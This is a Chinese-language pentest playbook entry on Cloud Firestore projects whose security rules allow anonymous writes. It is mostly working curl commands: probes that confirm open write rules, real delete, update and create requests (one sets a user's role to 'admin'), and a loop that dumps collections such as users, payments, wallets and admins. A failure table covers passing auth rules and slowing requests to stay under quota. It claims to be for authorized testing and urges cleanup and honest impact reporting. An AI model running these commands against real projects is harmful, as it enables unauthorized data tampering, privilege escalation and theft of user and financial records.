# Cloud Firestore 安全规则 allow write 全开 → 未认证匿名增删改生产数据

适用面：Firebase / GCP Cloud Firestore。安全规则对某集合（或 `match /{document=**}`
写了 `allow read, write: if true;`（早期 public/测试模式遗留），则 Firestore REST API v1 的
`documents:commit` 端点可被**完全匿名**调用：不需要 API key、不需要 OAuth token、不需要 idToken。
与只读泄露的区别：这是**可写**面，能 create / update / delete 生产文档，属于持久性数据篡改。

前提：已拿到 project ID（project ID ≠ project number）。取得方式见只读条目
`firestore-open-security-rules-unauth-documents-read`（前端 bundle、firebase-config.json、
`<project>.appspot.com` 的 403 回显等）。
同一业务栈通常不止一个 project（主站、日志、beta/测试），**每个 project 都要单独试**——
本项目实测 3 个 project（主业务、日志、beta）写规则全部全开。

---

## 1. 非破坏性定性：对不存在的文档发 delete

规则放行时这是一次空操作，**不改变任何数据**，非常适合在第三方生产库上做判定。

```bash
P=<PROJECT_ID>
curl -s -D - -X POST "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents:commit" \
  -H 'Content-Type: application/json' \
  -d "{\"writes\":[{\"delete\":\"projects/$P/databases/(default)/documents/species/zzNoSuchDoc_probe\"}]"
```

判据：
- `HTTP/2 200`
- body：`{"writeResults":[{}],"commitTime":"2026-11-10T21:31:43.404527Z"}`
- 请求未带 `Authorization`、未带 `?key=`

→ 说明安全规则对 delete 放行。不存在文档的删除不产生 writeResults 里的 updateTime 字段，
这是"成功但无副作用"的特征。

阴性对照（规则已收紧）：`403 {"error":{"code":403,"message":"Missing or insufficient permissions.","status":"PERMISSION_DENIED"}}`。

---

## 2. 第二重佐证：用过期 updateTime 触发版本前置条件

对**已存在**文档提交 update，但故意传一个明显错误的 base version。若规则层拒绝会直接 403；
若规则放行，请求会走到 Firestore 的乐观锁，返回 400 版本不匹配 —— 数据实际未变。

```bash
P=<PROJECT_ID>
# 先读一条文档，拿 name 与 updateTime
curl -s "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/species?pageSize=1"

curl -s -D - -X POST "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents:commit" \
  -H 'Content-Type: application/json' \
  -d '{"writes":[{"update":{"name":"projects/'"$P"'/databases/(default)/documents/species/<DOC_ID>","fields":{"probe":{"stringValue":"x"}}},"currentDocument":{"updateTime":"2000-01-01T00:00:00Z"}}]}'
```

判据：
- `HTTP/2 400`
- `{"error":{"code":400,"message":"the stored version (1677515307511922) does not match the required base version (946684800000000)","status":"FAILED_PRECONDITION"}}`
- **不是 403 PERMISSION_DENIED**

→ 请求已经被授权层放行，只是被并发控制挡下。这是证明"写规则全开"最干净的证据，且不改动数据。
回显里的 stored version 是真实文档的 updateTime 微秒值，同时泄露了该文档的版本信息。

---

## 3. 真实写入语法（仅在授权范围或测试项目内执行）

commit 是原子批写，`writes` 数组可混合多种操作，单请求上限 500 条。

```bash
P=<PROJECT_ID>
# delete
curl -s -X POST "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents:commit" \
  -H 'Content-Type: application/json' \
  -d '{"writes":[{"delete":"projects/'"$P"'/databases/(default)/documents/users/<DOC_ID>"}]}'

# update（带真实 updateTime 才会成功；省略 currentDocument 为盲写）
curl -s -X POST "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents:commit" \
  -H 'Content-Type: application/json' \
  -d '{"writes":[{"update":{"name":"projects/'"$P"'/databases/(default)/documents/users/<DOC_ID>","fields":{"role":{"stringValue":"admin"}}},"currentDocument":{"updateTime":"<从 GET 拿到的 updateTime>"}}]}'

# create（新文档）
curl -s -X PATCH "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/users?documentId=probe_9911" \
  -H 'Content-Type: application/json' \
  -d '{"fields":{"probe":{"stringValue":"x"}}}'
```

等价的可选写法：
- `POST .../documents/<col>?documentId=<id>`（无 documentId 时由服务端生成）
- `PATCH .../documents/<col>/<id>`（create-or-update）
- commit 里用 `{"update":{...}}` + `{"currentDocument":{"exists":false}}` 实现"仅在不存在时创建"

---

## 4. 证明"能真写"的最小闭环（探针 create → read → delete → 404 复核）

只对**新建探针文档**操作，不碰任何既有数据：

```bash
P=<PROJECT_ID>
DOC=zzProbeDoc_$(date +%s)
# a) create
curl -s -D - -X POST "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/zz_probe_col?documentId=$DOC" \
  -H 'Content-Type: application/json' \
  -d '{"fields":{"probe":{"stringValue":"intent"},"n":{"integerValue":"1"}}}'
#    → 200 + {"name":"projects/<P>/databases/(default)/documents/zz_probe_col/<DOC>",...,"createTime":"..."}
# b) 回读，确认字段一致
curl -s "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/zz_probe_col/$DOC"
# c) delete
curl -s -D - -X DELETE "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/zz_probe_col/$DOC"
# d) 复核已清理（必须做）
curl -s -o /dev/null -w '%{http_code}\n' "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/zz_probe_col/$DOC"   # 期望 404
```

干净集合（如 beta 项目）适合做这一步；生产集合不要这么做。

---

## 5. 影响面评估

结合开放读（通常同一规则集读写都开）先枚举：

```bash
P=<PROJECT_ID>
for c in users reports species orders payments withdrawals wallets config admins sessions events; do
  echo -n "$c "; curl -s "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/$c?pageSize=300" -o /tmp/$c.json -w '%{http_code} ' ; \
  python3 -c "import json;d=json.load(open('/tmp/$c.json'));print(len(d.get('documents',[])))" 2>/dev/null || echo 0
  sleep 1
done
```

统计"可篡改/可删除记录数"，并指出业务后果：
用户资料与账号标识（改成自己的 userId 做账号关联/接管铺垫）、上报/审计记录（删除痕迹）、
业务配置与开关（改费率、开活动）、余额/订单类集合（若存在则是资金面直通）。
注意区分"规则层无鉴权"与"实际业务影响"：数据稀薄/全是测试数据时，如实写成影响有限，
不要为了好看而夸大（本项目 3 个 project 中主项目仅 2 条 2020 年测试数据、beta 为空）。

---

## 6. 失败常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 `Missing or insufficient permissions` | 规则为 `allow write: if request.auth != null` | 先过 Firebase Auth 拿 idToken，带 `Authorization: Bearer <idToken>`；或查 App Check 门槛 |
| 403 `Cloud Firestore API has not been used in project ... before or it is disabled` | 项目未启用 Firestore | 换项目，不是漏洞 |
| 404 / `Project ... does not exist` | project ID 写错（用了 project number） | 回第 0 步重取 projectId |
| 400 `FAILED_PRECONDITION` 版本不匹配 | 规则已通过，只是 updateTime 过期 | 重新 GET 拿最新 updateTime 后重试 |
| 400 `INVALID_ARGUMENT` | commit body 结构错（writes 里 name 必须是完整资源路径） | 按 `projects/{p}/databases/(default)/documents/{col}/{id}` 拼 |
| 429 `RESOURCE_EXHAUSTED` | 匿名配额 | 降频 ≥1s/请求，合并成批写 |
| 200 但 writeResults 为空 | 极少数边缘/缓存行为 | 换一个不存在的 docId 重测 |

---

## 7. 记录模板

- project_id / 入口：`POST https://firestore.googleapis.com/v1/projects/<p>/databases/(default)/documents:commit`
- 探针 1（不存在文档 delete）回显：
- 探针 2（过期 updateTime update）回显与 stored version：
- 探针 3（真实 create → read → delete → 404）是否执行、是否清理：
- 可读集合 / 文档数 / 可写结论：
- 多 project 覆盖情况（哪些开、哪些关）：
- 实际业务影响（数据是否稀薄/是否为测试数据，如实写）：
